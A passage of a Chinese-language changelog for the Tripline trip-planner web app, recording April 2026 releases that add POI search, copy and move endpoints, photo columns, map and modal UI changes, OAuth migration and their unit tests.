- 新增 `tests/unit/map-day-photos.test.ts`（8 case）：valid JSON / NULL / 空字串 / 空陣列 / malformed / object（非陣列）/ 混合 valid+invalid filter / all-invalid。

### 部署順序
1. `wrangler d1 migrations apply trip-planner-db --env preview` — staging 先試
2. PR 預覽 deploy → 開 lightbox 看 placeholder 仍 OK（photos NULL 為常態）
3. `wrangler d1 migrations apply trip-planner-db` — production
4. 驗 prod lightbox 仍 graceful

### Pending（v2.13+ follow-up）
- **`scripts/populate-poi-photos.js`** — Wikimedia Commons API populate script（待寫）：
  - 為每個 POI by name query Commons → 抓 top result image + thumbUrl
  - Rate limit + cache + dry-run mode
  - Cron 每週掃 photos NULL 的 pois
- **User upload flow** — 直接上傳到 R2 + 寫 photos JSON
- **per-entry photo override** — 目前 photos 只在 pois master，未來可加 trip_pois.photos 覆寫

## [2.11.0] - 2026-04-26

**v2.10 Wave 2：InlineAddPoi 接 Nominatim search（PR5/3）**。發現 `/api/poi-search` 端點已經為 ExplorePage 寫好（v2.0 時期），所以 Wave 2 只需要 wire frontend — InlineAddPoi 從 PR3 純 placeholder 改成真實 search + add flow。

### Added
- **InlineAddPoi 真實 search** — 接 existing `GET /api/poi-search?q=&limit=10`（Nominatim proxy + 24h Cloudflare edge cache）。
  - Debounce 250ms（避免每按鍵 fetch）
  - MIN_QUERY_LEN = 2 字元才 fire（< 2 不 fetch）
  - AbortController cancel 前一次 in-flight 請求（避免 race）
  - Loading spinner 在 search input 右側
  - 結果列 max-height 360px scroll
- **InlineAddPoi 真實 Add** — 點 Add → POST `/api/trips/:id/days/:dayNum/entries` body `{ title, poi_type, lat, lng, source: 'user-search' }`。entries 端點內部 findOrCreatePoi 處理 POI master upsert。成功 → dispatch `tp-entry-updated` → DaySection refetch。
- **狀態 indicator** — Add button 「+ 加入」→ 「加入中…」 → 「✓ 已加」（success state，按鈕變成功色）。

### Changed
- **InlineAddPoi 拿掉 PR3 的 placeholder result 列 + disabled「附近 / AI 推薦」 chip** — 真 search 取代後不需要假 chip 占位。「🤖 AI 幫我找」 + 「✏️ 自訂景點」 chip 仍 route /chat 保留 fallback 出口。
- **`mapNominatimCategory()` helper** — Nominatim `class`（tourism/amenity/shop/...）→ Tripline poi_type 白名單（hotel/restaurant/shopping/parking/transport/activity/attraction），對齊 entries POST 的 ALLOWED_POI_TYPES。

### Internal
- `tests/unit/inline-add-poi.test.tsx` 完全重寫（從 9 case → 16 case）：
  - collapsed / expand / close
  - chat fallback chip URL 對
  - search enabled、< MIN_QUERY_LEN 不 fetch、debounce 250ms、cancel 前一次
  - results 渲染、empty hint、upstream error
  - Add → POST entries（URL + method + body 正確 + 含 poi_type mapping）
  - 成功 → dispatch tp-entry-updated + 「✓ 已加」 state、失敗 → error display
- 用 `vi.useFakeTimers()` + `vi.advanceTimersByTime()` 測 debounce — 不依賴真實時間。

### Backend（無改動 — Nominatim proxy 已存在）
- `functions/api/poi-search.ts` 早為 ExplorePage 寫好，沒重做。`Cache-Control: public, max-age=86400` 走 Cloudflare edge cache 24h，無需 KV 設定。User-Agent header `Tripline/1.0 (https://trip-planner-dby.pages.dev)` 已合 Nominatim ToS。
- 規劃中的「server-side rate limit per-user」 暫不做 — Cloudflare edge cache 已能擋掉大部分重複請求，且 Nominatim 的 IP-level rate limit 是上游而非我方責任。需要時 follow-up 再加。

### Pending（Wave 3 即將跟上 PR6）
- `pois.photos` JSON column migration
- Wikimedia Commons populate script
- StopLightbox photo carousel wire（取代「📷 照片功能即將推出」 placeholder）

## [2.10.0] - 2026-04-26

**v2.10 Wave 1：copy + move + StopDetailPage 清理（PR4/3）**。把 v2.9 PR3 的 ⎘/⇅ button standalone 元件接上 backend。`/trip/:id/stop/:eid` 老 deep-link 改 redirect 到 trip 詳情頁，刪 StopDetailPage 整支死碼。後續 Wave 2 接 POI search、Wave 3 接 photos。

### Added
- **POST `/api/trips/:id/entries/:eid/copy`**（`functions/api/trips/[id]/entries/[eid]/copy.ts`） — body `{ targetDayId, sortOrder?, time? }`，複製 entry 到目標 day。targetDay 必驗屬同 trip（防越權）。sortOrder 預設追加到目標 day 末尾。audit log action='insert' diff 含 `copiedFromEntryId` 反向追溯。註：trip_pois 不複製（schema 含 hotel/timeline/shopping context 較複雜，需要時 follow-up）。
- **PATCH `/api/trips/:id/entries/:eid` 加 `day_id` 進 ALLOWED_FIELDS** — 跨天 move via 既有 PATCH 流程（perm / audit / diff 全 free）。day_id 必驗屬同 trip（同 copy 防護），非 integer → 400、不存在 → 404、跨 trip → 403。
- **`TripDaysContext`**（`src/contexts/TripDaysContext.tsx`） — 輕量 day-list snapshot（`DayOption[]`），讓 RailRow 不用 prop drill 4 層就能拿到 popover 用的 day 選項。
- **TimelineRail expanded row 接 ⎘/⇅ button** — 點開 EntryActionPopover (action='copy' or 'move')，confirm → fetch → dispatch `tp-entry-updated`。≥2 days + dayId 才顯示按鈕。

### Changed
- **EntryActionPopover 新增 `onConfirm?` prop** — 給 callback 即啟用 wired mode：confirm 不再 disabled、隱藏「即將推出」notice、改顯示「請先選擇目標日」tooltip 直到 user 選好。fallback 走 v2.9 PR3 mock 模式（standalone tests 仍可跑）。新增 loading state（「複製中…」）+ error display（role=alert）。
- **TripPage 提供 `TripDaysContext.Provider`** — 從 `dayNums + allDays + daySummaryMap` 推 `DayOption[]` 給後代。
- **`/trip/:tripId/stop/:entryId` 改 redirect** — 不再 render StopDetailPage，改 `<Navigate to={`/trips?selected=${tripId}&focus=${entryId}`} />`。舊分享 link 仍 land。`StopDetailRedirect` 元件處理 useParams + 構造 URL。
- **DaySection 傳 `dayId` 給 Timeline → TimelineRail** — 為了 ⎘/⇅ popover 知道「目前那天」要 disabled。

### Removed
- **`src/pages/StopDetailPage.tsx`** — 整支刪。PR2 後 list 不再連到，現在 URL 也走 redirect，這支 component 沒人 render 了。
- **`tests/unit/stop-detail-topbar-layout.test.tsx`** — 對應 test 一併刪。
- **main.tsx StopDetailPage lazy import** — 拿掉。

### Internal
- 新增 `tests/api/entry-copy-move.integration.test.ts`（10 case） — 涵蓋 copy 200、跨 trip 403、targetDay 不存在 404、未認證 401、targetDayId 非 number 400、sortOrder 預設追加、PATCH day_id move 200、跨 trip 403、不存在 404、非 integer 400。
- `tests/unit/entry-action-popover.test.tsx` 新增 4 case for wired mode — confirm enables after pick day、onConfirm payload、error display、wired hides pending notice。
- `tests/unit/timeline-rail-inline-expand.test.tsx` 新增 9 case for ⎘/⇅ wire — buttons 顯示條件、popover open、PATCH/POST URL+body 正確、tp-entry-updated dispatch、current day disabled。
- `docs/plans/v2.10-backend-backlog.md` — 整份 v2.10 計畫紀錄（5 件事拆 3 波 + 風險 + Wave 2/3 pending）。

### Pending（v2.11+）
- Wave 2：POI search Nominatim proxy + InlineAddPoi 接 search input（即將開 PR5）
- Wave 3：`pois.photos` JSON column + Wikimedia Commons populate + StopLightbox photo carousel
- Follow-up：trip_pois copy 支援（hotel context override）、TripsListPage 接 `?focus=:eid` 自動展開 inline expand + lightbox

## [2.9.0] - 2026-04-26

**Mindtrip-parity 補強 PR3：3 個 V3 mockup 元件完成 — StopLightbox（⛶ 放大檢視）+ EntryActionPopover（⎘⇅ copy/move）+ InlineAddPoi（取代 /chat Link）**。Pure UI scaffolding，照 mockup 做出視覺 + 互動結構，但 search / copy / move 端點還沒上 backend，buttons 標 disabled +「即將推出」tooltip。**已 wire**：⛶ 放大檢視 + InlineAddPoi。**未 wire**：EntryActionPopover（standalone 元件 + tests 完備，待 v2.10 接 ⎘⇅ button 入 TimelineRail 同時上 backend）。

### Added
- **`StopLightbox`**（`src/components/trip/StopLightbox.tsx`） — Fullscreen detail modal：左側照片區 placeholder（「照片功能即將推出」hint）+ 右側 meta pills (★ rating / clock 時段 / 📍 地址) + description + note 大字閱讀區 + locations chips（連 Google Maps）。ESC / ✕ / backdrop click 三個 close path。aria-modal + aria-labelledby 完整。
- **`EntryActionPopover`**（`src/components/trip/EntryActionPopover.tsx`） — ⎘ copy / ⇅ move popover（單一元件，action prop 切換 heading + CTA verb）：day picker 顯示 swatch + 已有 stop 數 + 目前那天 disabled + aria-pressed 切換、time slot select（同原時段 / 早上 / 午餐 / 午後 / 晚餐 / 自訂）、Confirm button **disabled + tooltip**「Copy/Move 端點即將推出」+ warning note。
- **`InlineAddPoi`**（`src/components/trip/InlineAddPoi.tsx`） — 取代 DaySection 的 `<Link to="/chat?...">+ 在 Day N 加景點</Link>` 為 inline 展開卡片：collapsed 時跟原 dashed-border button 視覺一致；expanded 時 search input（disabled + placeholder「改用 AI 助理」）+ chips（🤖 AI 幫我找 / ✏️ 自訂景點 → 兩個都 routes /chat 保留現有出口；📍 附近 / ⭐ AI 推薦的 → disabled）+ 3 筆 placeholder result 列（disabled「+ 加入」）+ pending notice。
- **`StopLightbox` 接到 TimelineRail** — expanded row 頂端新增「⛶ 放大檢視」accent chip button。點下開 lightbox。

### Changed
- **DaySection 加景點 affordance** — 從 `<Link to="/chat?...">` 換成 `<InlineAddPoi tripId dayNum />`。原 `.day-add-stop-row / .day-add-stop-btn` CSS 移到 `InlineAddPoi.tsx` 的 SCOPED_STYLES。
- **TimelineRail 展開列頂端新增 action row** — `tp-rail-actions`，目前只有 ⛶ 放大檢視一顆。⎘/⇅ 按鈕等 v2.10 backend 上線同步加。

### Internal
- 新增 3 個測試檔（共 29 case）：
  - `tests/unit/stop-lightbox.test.tsx`（9） — render / open-close / 內容 / photo placeholder / ESC / backdrop / content click 不關
  - `tests/unit/entry-action-popover.test.tsx`（11） — render copy/move heading / 當前 day disabled / pressing 切換 / time slot select / **confirm disabled + tooltip 驗證** / cancel
  - `tests/unit/inline-add-poi.test.tsx`（9） — collapsed → expand / search disabled / placeholder results disabled / AI/custom chip 連 /chat URL 對 / pending notice
- `EntryActionPopover` 採 `aria-pressed` + `aria-disabled` 而非自製 active state，screen-reader friendly。
- `StopLightbox` 用 `<MarkdownText>` render description / note，跟 timeline 內 inline display 行為一致（避免 user 在 lightbox 看到 raw markdown）。

### Pending（v2.10 計畫）
- POI search endpoint（或 Nominatim proxy）→ 接 InlineAddPoi search input
- `POST /api/trips/:id/entries/:eid/copy` 端點 + TimelineRail ⎘ button
- `PATCH /api/trips/:id/entries/:eid` 加 `day_id` 進 ALLOWED_FIELDS（或新 move 端點）+ TimelineRail ⇅ button
- `entry_photos` table 或 `pois.photos` JSON column → 接 StopLightbox 照片區
- StopDetailPage / `/trip/:id/stop/:eid` 路由清理（PR2 已留為 deep-link orphan）

## [2.8.0] - 2026-04-26

**Mindtrip-parity 補強 PR2：TimelineRail 反轉成 V3 inline expansion + click-to-edit 備註**。反轉 2026-04-19 commit 01382db「整行可點跳詳情頁」的決策 — 點 stop row 改成 toggle 內嵌 detail panel（描述 / 地點 / 備註），不再 navigate 到 StopDetailPage。備註欄位 click-to-edit + Cmd+Enter 儲存 / ESC 取消 + PATCH `/api/trips/:id/entries/:eid`。儲存成功後 dispatch `tp-entry-updated` 給 TripPage 觸發 refetchCurrentDay。

### Added
- **TimelineRail inline expand** — accordion 行為（一次只展開一個 row），expand 時 caret `›` 旋 90° 變 `⌄`，detail panel slides in 160ms。aria-expanded / aria-label 完整。
- **備註 click-to-edit** — 點備註區塊 → 變 textarea + Terracotta accent border + 3px focus ring。Cmd+Enter / ⌘+↩ 儲存 → PATCH 後 dispatch event。ESC 取消、textarea 寬度 100% / min-height 88px / resize vertical。空備註顯示 「+ 加備註」 dashed-style placeholder。
- **儲存中狀態 + 錯誤訊息** — 「儲存中…」label + disabled 雙鈕；PATCH 失敗顯示 inline error（role=alert）。
- **`tp-entry-updated` window event** — `{ tripId, entryId }` detail，TripPage 接收後呼叫 `refetchCurrentDay` 同步 timeline / map / sheet。

### Changed
- **TimelineRail click 行為**：`useNavigate('/trip/:id/stop/:eid')` → `setExpandedId(toggle)`。`/trip/:id/stop/:eid` URL 仍可直接訪問（StopDetailPage 保留為 deep-link share 用途），但列表已不再點到。
- **TimelineEvent.tsx 縮成 type-only module** — Timeline.tsx 早已 only render TimelineRail，TimelineEvent component 是 orphan。PR2 刪 component 程式碼，保留 `TimelineEntryData` / `TravelData` 兩個 type（5 個檔案還在 import）。

### Internal
- 新增 `tests/unit/timeline-rail-inline-expand.test.tsx`（13 case）— 涵蓋 collapse default / click expand / accordion 切換 / aria-expanded / 備註 click-to-edit / ESC 取消 / Cmd+Enter PATCH / Save button / event dispatch / 空備註 placeholder。
- 新增 `RailRow` sub-component 隔離每 row 的 useState（編輯/儲存狀態）— 避免父層 single-source state 互相干擾。
- TripPage 新增 `tp-entry-updated` listener（line 191–199）— 走既有 `refetchCurrentDayRef.current?.()` pattern，跟 online-restore listener 對齊。

## [2.7.0] - 2026-04-26

**Mindtrip-parity 補強 PR1：NewTripModal V1 split-hero v2 + 手機 map carousel polish**。/tp-claude-design 跑完 6 個 mockup，使用者選 V1 split-hero（新增行程）+ V3 inline-expand（編輯景點）— 本 PR 拿掉 NewTripModal 老的單欄表單，做成左 hero + 右 form 的 split-screen，並補齊「彈性日期」模式（numeric stepper + 6 個月 carousel）。順手把 GlobalMapPage 手機底部 stop carousel 那塊裝飾色塊拆掉、card 縮成 150px。PR2/3 後續跟上。

### Added
- **NewTripModal split-hero pane** — 左側 SVG 風景插圖（自繪、無 CDN 依賴）+ Terracotta 漸層 + social proof 卡片（avatars + 「已有 1,247 個行程在 Tripline 上分享」+ 平均規劃時間）。第一屏即承載 value prop，避開 title-screen anti-pattern。`<768px` 下 hero 收成上方 banner，form 全寬下接。
- **彈性日期 numeric stepper** — `−  5 天  +` 控件，1–30 天範圍，clamp 邊界。對齊 mindtrip 8:32.17 「How many days?」pattern。
- **月份 carousel** — 顯示未來 6 個月（含 emoji icon：❄️🌸☀️🏝️🍁🍂），horizontal scroll-snap，aria-pressed 控件 active state。submit 時用該月 1 日當 start，+ (days−1) 當 end。
- **`totalTrips` prop** — hero social proof 數字可從外部傳入（預設 1247 placeholder），未來接 API 可動態更新。

### Changed
- **NewTripModal max-width 460px → 880px** — 容納 split-screen layout。Form pane 維持 flex-column 結構，新增 close button 在右上。
- **`apiFetchRaw` 取代 raw `fetch('/api/trips')`** — 解 CR-4 違規，修復沒走 `reportFetchResult` 造成 online/offline detection 失準的隱患。
- **`segmented` button tap target 復原 44px** — refactor 過程意外從 44 降成 36，違反 H4，改回。
- **GlobalMapPage 手機底部 stop carousel 拆裝飾色塊** — 移除 `.pc-cover` 60px Terracotta 漸層 block；card width `flex: 0 0 200px` → `150px`，padding `10px` → `10px 12px`。手機一屏可見 2.2 張卡片（露出下一張 teaser），縮 30% 不犧牲字級。

### Internal
- 新增 `tests/unit/new-trip-modal.test.tsx`（11 個 case）— 涵蓋 hero pane 渲染、`totalTrips` prop、numeric stepper +/− clamping、月份 carousel selection、flexible submit 算 dates 正確（month-1st + days−1）、fixed-date regression。
- `vi.useFakeTimers({ toFake: ['Date'] })` 模式 — 月份 carousel 需 deterministic「current month」，但 testing-library `waitFor()` 要 real setTimeout 才能 poll。

## [2.6.2] - 2026-04-26

**`/map` 對齊 mockup-map-v2 — 9 個 issue 一起修**。trip switcher 不再被 leaflet zoom 壓住、桌機 sheet 補 ✕ close + 跳到行程 button + 同日其他 stop mini-list、cluster 數字 icon 點下去自動 zoom 展開、mobile 補底部 stop carousel 左右滑、加 全覽 + 我的位置 pill button。

### Added
- **Sheet header「✕ 關閉」+「跳到行程」accent button** — 對齊 mockup `.sheet-header`。✕ 清掉 `selectedPinId` 回到 empty state；「跳到行程」accent fill 跳到 `/trips?selected=...`。
- **Sheet「同日其他 stop」mini-list** — 顯示選中 pin 那天的所有 stops（time + dot + 名稱），active 高亮 accent，點 row 即切換 selected pin。對齊 mockup `.day-stop-mini`。
- **Sheet meta chips 完整化** — 國家 / 類型（住宿）/ 時間 / ★ rating，對齊 mockup `.sheet-poi-meta`。
- **Bottom-left「▣ 全覽 / ⊕ 我的位置」pill bar** — `fitBounds` 把所有 pins 收成一個畫面、`navigator.geolocation` 取座標 flyTo 14 zoom。對齊 mockup `.map-action-bar`。
- **Mobile 底部 POI carousel** — 顯示 active 那天（或選中 pin 那天）的所有 stops，水平滑動 + scroll-snap，點 card 切 selected pin（同步 sheet + 地圖 flyTo focus）。對齊 mockup `.mobile-poi-stack`。
- **Cluster 點擊 → 自動 zoom 展開** — `OceanMap` 給 cluster marker 加 click handler，呼叫 `supercluster.getClusterExpansionZoom` 算展開 zoom level，setView 過去；fallback 是 `currentZoom + 2`。

### Changed
- **Leaflet 內建 zoom +/- 從 topleft 搬 bottomright** — 避免跟左上 trip switcher overlap，對齊 mockup `.map-control-stack`。`useLeafletMap` 加 `zoomControlPosition` option，`OceanMap` 加同名 prop 透傳，`GlobalMapPage` 傳 `'bottomright'`。
- **Trip switcher z-index 20 → 1000** — 之前在某些 viewport 被 leaflet panes (z-index 600+) 壓住，現在用 1000 確保始終浮在最上層。
- **Sheet 結構改 `.sheet-header` + `.sheet-body` flex column** — header 固定不滾、body 內容可滾、整體高度撐滿 sheet pane。

### Internal
- `OceanMap` 新增 `onMapReady?: (map: L.Map | null) => void` prop — 給 `GlobalMapPage` 拿 leaflet 實例做 fitBounds / setView。one-shot on mount + null on cleanup。
- `useLeafletMap` 重構 zoom control：原本走 `L.map({zoomControl})` 拿不到 position，改 `L.map({zoomControl: false})` + 條件式 `L.control.zoom({position}).addTo(instance)`。

## [2.6.1] - 2026-04-26

**Mindtrip-parity DX：新增行程升級成 destination-first + 加景點 affordance + chat markdown 防呆**。/devex-review 發現我們 NewTripModal 比 mindtrip 弱（只給名稱+兩顆日期 vs 對方 destination + flexible/select dates + preferences），DaySection 沒有「加景點」入口（必須記得有 chat 模式），chat 渲染遇到 reply 含字面 `\n` 或單顆 tilde（價格範圍 `￥100~300`）就破版。這版補齊三個。Sidebar 同步拿掉 destructive 的「登出」link，改走 /settings/sessions device row revoke。

### Added
- **NewTripModal destination-first** — 從「行程名稱 + 出發/回程」改成「目的地 + 日期模式 + 偏好」。目的地是主欄位（placeholder「沖繩・京都・首爾・台南...」），日期改 segmented control「選日期 / 彈性日期」，彈性模式自動填今天 + 5 天佔位。新增「想做什麼？（選填）」textarea 寫進 trip.description。Country 自動偵測（沖繩/京都→JP、首爾→KR、台北→TW、曼谷→TH）。
- **DaySection「+ 在 Day N 加景點」入口** — 每個 day 的 timeline 末端加 dashed-border 按鈕，點下去帶 `?tripId=...&prefill=幫我加 Day N 的景點：` 跳到 `/chat`，input 自動聚焦尾端，URL query 用完即清避免重 prefill。Chat 流是 POI 編輯的官方路徑（tp-request → Mac Mini Claude），但之前沒入口 user 不會發現。
- **ChatPage prefill via searchParams** — `useSearchParams` 讀 `?tripId` 切 active trip + `?prefill` 填 input。

### Changed
- **Sidebar 拿掉「登出」link** — 避免 destructive action 跟主要 nav 同框，誤點機率降低。登出走 account chip → `/settings/sessions` 內的 device row revoke。
- **NewTripModal segmented control 守 44px tap target** — terracotta-preview 的 `.nav-tabs` 用 36px 是 mockup 簡化，實作守住 Apple HIG 最小觸控目標確保手機不誤點。

### Fixed
- **Chat markdown 渲染遇字面 `\n` 跟單顆 tilde 破版** — `renderMarkdown` 加 defensive normalize：`\\n`（雙重 JSON encode 進來的字面 backslash-n）→ 真換行；單顆 `~`（如 `Day 3~4`、`￥100~300`、`￥3,000~`）escape 成 `\~` 避免 GFM strikethrough 把整段文字吃掉。雙顆 `~~text~~` 仍保留 strikethrough 行為。

## [2.6.0] - 2026-04-26

**`/chat` 接通 Mac Mini tp-request + `/map` trip switcher + ManagePage 廢棄**。Chat 頁載入時帶歷史對話（每筆 tp-request row 渲染為 user/assistant bubble pair），未完成的 inflight 自動 resume SSE。前端 POST `/api/requests` 不再傳 mode — server 預設 `trip-plan`，tp-request skill 自動判別「改行程 vs 問建議」。`/map` 從 chip-filter 多 trip 改為 dropdown trip-switcher 模式（一次顯示一個行程，切換／空狀態 CTA），polyline 用 OceanMap 內建 useRoute 走真實導航線。Legacy `/manage` 編輯器移除，redirect 到 `/chat`。AdminPage 重新對齊 V2 terracotta-preview design。

### Added
- **Chat 歷史對話載入** — `ChatPage` 切 trip 時 `GET /api/requests?tripId=X&sort=asc&limit=20`，每筆 row 轉 user message + assistant reply（markdown 渲染）。Status `open`/`processing` 的 prior-session row 自動 resume SSE，typing dot 等 Mac Mini 回 reply 後就地替換。
- **`/map` trip switcher** — `GlobalMapPage` 完整重寫：左上 floating header 帶 dropdown 切 trip + N stops/M days meta，地圖用 `OceanMap mode="overview"` 真實導航折線（per-day polyline + hotel sortOrder=-1 入線），點 marker 在右側 sheet 顯示 POI detail（mobile 用底部浮卡）。沒任何 trip → terracotta hero card「+ 新增行程」。
- **AdminPage V2 重設計** — 包 AppShell + DesktopSidebarConnected + GlobalBottomNav，page heading 用 `.tp-page-heading`（crumb「管理」+ h1「權限管理」），三 sections 包進 `.tp-admin-section` 卡片。Trip select / permission list / add member 全部對齊 terracotta tokens。加 admin gate effect（非 admin redirect `/trips`）。
- **「管理」sidebar nav 連 /admin** — gear icon，admin-only 顯示（`email === lean.lean@gmail.com`）。

### Changed
- **`POST /api/requests` mode 變 optional** — 沒給 default `'trip-plan'`（滿足 DB CHECK constraint），tp-request skill 自己看 message 自動判別意圖。前端不再傳 mode 欄位。
- **`/manage` redirect → `/chat`** — 路由 `<Navigate to="/chat" replace />`，舊 bookmark 直接落到 chat 頁。`LoginPage` 預設 redirect、`Placeholder` default ctaHref、`BottomNavBar` 助理 tab 全改 `/chat` 或 `/trips`。
- **Sidebar nav matchPrefixes** — 「行程」拿掉 `/manage`、「管理」改只匹配 `/admin`。GlobalBottomNav 同步。
- **Sidebar 拿掉「+ 新增行程」按鈕** — 入口移到 TripsListPage（trailing dashed card / hero CTA）跟 GlobalMapPage empty state。Sidebar 底部只剩 ThemeToggle + account-card + 登出。

### Fixed
- **ChatPage empty state 文案對齊新 mode-less 行為** — 「有什麼要改、要加、要換，或者只是想問建議都可以。AI 會自動判斷是要動行程還是純對話」對應 skill 自動判別。
- **Sidebar 「管理」icon** — 之前 `'settings'` icon 不在 Icon library，render 出空白；改 `'gear'`（library 有定義）。

### Removed
- **`src/pages/ManagePage.tsx` (323 行)** — Legacy AI editor 由 `/chat` 取代（chat 走同一條 tp-request pipeline，UX 更簡潔）。
- **`tests/unit/request-api-v2.test.js`** — coupled to ManagePage.tsx，整檔刪除。

## [2.5.0] - 2026-04-26

**V2 design polish + 4 placeholder pages 變 functional**。把累積的 design 議題（DayNav 留白、day 錨點被 sticky strip 遮、桌機 sheet 上方空白、三欄捲動互踩、新增行程連結錯位）一次掃乾淨；同時把 `/chat` `/map` `/manage` `/explore` 四個 placeholder 變成可用 MVP，`/chat` 直接接 Mac Mini tp-request pipeline + SSE。地圖 polyline 規格寫進 DESIGN.md（飯店為當日線首），sidebar 加 admin-only「管理」連結 + 深淺模式 toggle。

### Added
- **`/chat` AI 對話 MVP** — `ChatPage` 接 `POST /api/requests` `{tripId, mode:'trip-plan'}` + `useRequestSSE` 監聽狀態 + `GET /api/requests/:id` 拿 reply 渲染 markdown。trip picker dropdown 切 active trip（寫 `LS_KEY_TRIP_PREF`），4 顆 suggestion chip 冷啟，輸入框 Enter 送出 / Shift+Enter 換行 / aria-label。
- **`/map` 全域 leaflet 地圖** — `GlobalMapPage` 用 `useLeafletMap` 渲染所有自己有權限行程的 POI，每 trip 一色（10 色 terracotta palette）。Per-day polyline 串接 hotel + entries by sortOrder（跨 day 不連線）。左上 chip 可逐 trip toggle 隱藏，點 marker 在右側 sheet 顯示 POI 細節 + 「打開行程」CTA，mobile 改用底部浮卡。
- **`/explore` tabs + multi-select + add-to-trip** — 兩 tab（搜尋 / 儲存池），儲存池卡片加 checkbox + sticky toolbar，多選後「加入行程」開 trip picker modal（POST entries endpoint 待接通則 toast 提示 + 切到該 trip）。
- **`NewTripContext` 全域新增行程 modal** — 取代各頁分散的 prop drilling，Sidebar / TripsListPage 三入口（trailing dashed card / 空 hero CTA / sidebar 底部按鈕）共用同一個 modal。POST `/api/trips` 含 auto slug + 4-char base36 suffix tripId。
- **`ThemeToggle` 共用元件** — 三段式 segmented（淺 / 自動 / 深），sidebar 底部 + SessionsPage 帳號 actions block 共用。
- **桌機 sidebar admin-only「管理」nav 項** — `DesktopSidebarConnected` 用 `email === lean.lean@gmail.com` gate，普通用戶看不到。`/manage` 同步加 admin gate effect（非 admin redirect `/trips`）。
- **桌機 sidebar account-card 變 Link** — 點擊進 `/settings/sessions`，作為桌機帳號入口。
- **手機 SessionsPage 加 ThemeToggle + 登出按鈕** — mobile 帳號 tab（連到 `/settings/sessions`）落地後直接看到深淺模式切換 + 紅框登出 button。
- **DESIGN.md「地圖 Polyline 規格」section** — 新章節明訂飯店為當日 polyline 起點（sortOrder=-1 自然成為線首），跨 day 不連線，hotel marker 仍維持 ink 色不違反 Stop Type Color Convention。

### Changed
- **DayNav mobile 留白方向** — `.ocean-day-strip` mobile padding `8px 16px` + 拿掉負 margin，strip 改在 `.ocean-page` 16px gutter 內；對齊 `mockup-trip-v2.html .mobile-day-strip` 樣式。
- **Day section 錨點實作** — `.ocean-day > .ocean-hero { scroll-margin-top }` 取代 `.ocean-day {...}`，因為 `id="day{N}"` 實際在 `.ocean-hero` 上，原本寫法 silently no-op；mobile 96px、desktop 200px、sheet 內 96px。
- **AppShell 三欄獨立捲動** — `.app-shell { height: 100dvh }`（原 min-height 讓 grid 隨內容漲），加 `overscroll-behavior: contain` 給 sidebar / main / sheet，scroll-chaining 不再傳到 document 或別欄。
- **行程 sheet 內 ocean-page padding-top: 0** — `.app-shell-sheet` 內覆蓋預設 28px top padding，並把 `.ocean-day-strip top: 64px` 收掉，桌機 sheet 不再有為已不存在的 topbar 預留的 64px 空白。
- **noShell 模式 TripPage 不渲染 Footer + FooterArt** — embedded 在 sheet 時把裝飾性 footer 拿掉（sheet 是窄欄，footer 浪費垂直空間）。
- **Manage page 變 admin-only** — 透過 `useCurrentUser` 比對 admin email；同時 sidebar nav matchPrefixes 把 `/manage` 從「行程」item 移出，改歸到 admin-only「管理」item。
- **OceanMap polyline 含 hotel** — `buildSegments` 拿掉 `filter(p => p.type === 'entry')`，改 `sort((a,b) => a.sortOrder - b.sortOrder)`，hotel sortOrder=-1 自然落在線首。

### Fixed
- **桌機 sheet 上方空白** — `.app-shell-sheet .ocean-page` padding-top 收掉 + `.ocean-day-strip` top:0/margin:0，sheet 不再有空白帶。
- **TimelineEvent stop click 在 embedded 模式無反應** — 用 `useTripId()` context hook 取代 `useParams`（在 `/trips?selected=` URL 拿不到 :tripId param）。
- **Mobile DayNav 點天數無錨點 scroll + 滑動不換 active day** — `scrollToDay` 改 `header.scrollIntoView`；scroll-spy listener 用 `findScrollContainer` 走父鏈到 `.app-shell-main` 真實 scroller。
- **新增行程連結錯誤** — sidebar 底部「+ 新增行程」按鈕在非 `/trips` 頁面 onClick 為 undefined 沒反應，改成全域 `useNewTrip().openModal` 預設行為。

### Removed
- **舊的 `.ocean-day { scroll-margin-top: 130/210px }`** — 規則放錯 element 上根本沒 hit，改寫到 `.ocean-day > .ocean-hero`。
- **TripsListPage local NewTripModal state** — 統一改用 `useNewTrip()` context；trailing card / hero CTA / sidebar 三入口共用一份 modal mount。

## [2.4.0] - 2026-04-25

**V2 OAuth full cutover + V2 design audit follow-ups**。Cloudflare Access 全拆，Tripline 自建 V2 OAuth 接管所有 auth（瀏覽器 session cookie + CLI Bearer token）。5 個 auth page 對齊 mockup-v2 桌機 split-screen + brand hero pane。3 個 settings page wrap 進 AppShell。新增 `/trips` landing page 帶 country-keyed peach-gradient trip cards。詳見 `docs/v2-design-audit-2026-04-25.md` + `.gstack/deploy-reports/2026-04-25-pr317-321-deploy.md`。

### Added
- **Auth pages 桌機 split-screen + brand hero pane**（≥1024px）— `/login` / `/signup` / `/login/forgot` / `/auth/password/reset` / `/signup/check-email` 桌機版改成 1fr/1fr grid，左 form card、右 terracotta gradient brand hero 帶 eyebrow + headline + features + footnote。手機（<1024px）維持單欄 centered card 不變。共用 `src/components/auth/AuthBrandHero.tsx`。
- **`/trips` landing page** — 新 `TripsListPage` 顯示登入用戶有權限的行程，每個 trip 渲染為 16/9 peach-gradient card（JP terracotta / KR cocoa / TW amber / 其他 warm-stone），點進去 → `/trip/:tripId` detail。
- **Settings AppShell wrap** — `/settings/connected-apps` / `/developer/apps` / `/settings/sessions` 包進 `AppShell` 帶 `DesktopSidebarConnected`，桌機看到 sidebar nav + account chip。
- **CLI service token 流程** — `/api/oauth/token` `grant_type=client_credentials`（RFC 6749 §4.4），confidential client、scope 限制、無 refresh token。對應 `scripts/lib/get-tripline-token.js` helper（auto-loads `.env.local`、60s pre-expiry refresh、`/tmp/tripline-cli-token-<uid>.json` cache）+ `scripts/provision-admin-cli-client.js` 一次性 provisioning。
- **`/api/public-config`** — side-effect-free probe endpoint，前端拿 `{ providers: { google }, features: { passwordSignup, emailVerification } }` graceful 渲染（沒設 `GOOGLE_CLIENT_ID` 時 LoginPage 自動隱藏 Google 按鈕）。
- **V2 Terracotta theme** — `css/tokens.css` 全面遷移 `--color-accent: #D97848` / `--color-background: #FFFBF5` / `--color-foreground: #2A1F18` + warm-tinted shadows，dark mode 換 deep-cocoa 對齊。`DESIGN.md` header 改 V2 Terracotta + canonical Palette table。
- **`useRequireAuth` hook** — `src/hooks/useRequireAuth.ts` wrap `useCurrentUser`，`user === null` 時 navigate `/login?redirect_after=...`。套到 ManagePage / AdminPage / ConnectedAppsPage / SessionsPage / DeveloperAppsPage。
- **SessionsPage unit test** — `tests/unit/sessions-page.test.tsx` 13 tests 補齊 V2-P6 multi-device session 管理 page 的覆蓋率。
